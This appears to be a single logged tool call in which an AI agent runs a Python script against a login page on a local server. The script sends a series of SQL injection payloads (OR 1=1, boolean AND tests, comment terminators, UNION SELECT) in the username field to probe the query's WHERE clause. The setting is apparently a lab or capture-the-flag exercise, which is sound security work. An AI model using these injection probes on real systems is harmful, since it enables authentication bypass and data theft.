# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse\n# probe WHERE clause shape: compare AND-true vs AND-false with ghost user\nfor u in [\"xxx' OR '1'='1\", \"xxx' AND '1'='1\", \"xxx' AND '1'='2\", \"xxx' -- -\", \"xxx' #\", \"xxx' UNION SELECT NULL-- -\", \"xxx' UNION SELECT 'zzz'-- -\", \"' OR 1=1#\", \"admin\" ]:\n    data=urllib.parse.urlencode({'username':u,'password':'zzz','submit':'submit'}).encode()\n    r=urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    print(repr(u),'-\u003e',r.read().decode())\nEOF","timeout":60},"identifier":"probe_where_shape"}
```

